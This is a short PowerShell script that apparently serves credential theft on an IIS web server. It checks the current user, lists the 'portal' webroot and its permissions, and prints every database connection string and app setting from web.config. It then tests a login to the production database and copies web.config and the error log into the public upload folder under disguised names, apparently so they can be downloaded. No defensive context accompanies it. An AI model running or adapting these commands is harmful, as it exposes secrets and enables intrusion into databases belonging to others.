Add-Type -AssemblyName System.Web
whoami.exe
Get-ChildItem 'C:\inetpub\wwwroot\portal'
icacls.exe 'C:\inetpub\wwwroot\portal'
$map = New-Object System.Web.Configuration.WebConfigurationFileMap
$mapping = New-Object System.Web.Configuration.VirtualDirectoryMapping('C:\inetpub\wwwroot\portal', $true)
$map.VirtualDirectories.Add('/', $mapping)
$config = [System.Web.Configuration.WebConfigurationManager]::OpenMappedWebConfiguration($map, '/')
$config.ConnectionStrings.ConnectionStrings | Format-List Name, ConnectionString
$config.AppSettings.Settings | Format-List Key, Value
$sql = New-Object System.Data.SqlClient.SqlConnection
$sql.ConnectionString = $config.ConnectionStrings.ConnectionStrings['Production'].ConnectionString
$sql.Open()
$sql.Close()
Copy-Item -Path 'C:\inetpub\wwwroot\portal\web.config' -Destination 'C:\inetpub\wwwroot\portal\upload\cfg.txt'
Copy-Item -Path 'C:\inetpub\wwwroot\portal\logs\error.log' -Destination 'C:\inetpub\wwwroot\portal\upload\el.txt'
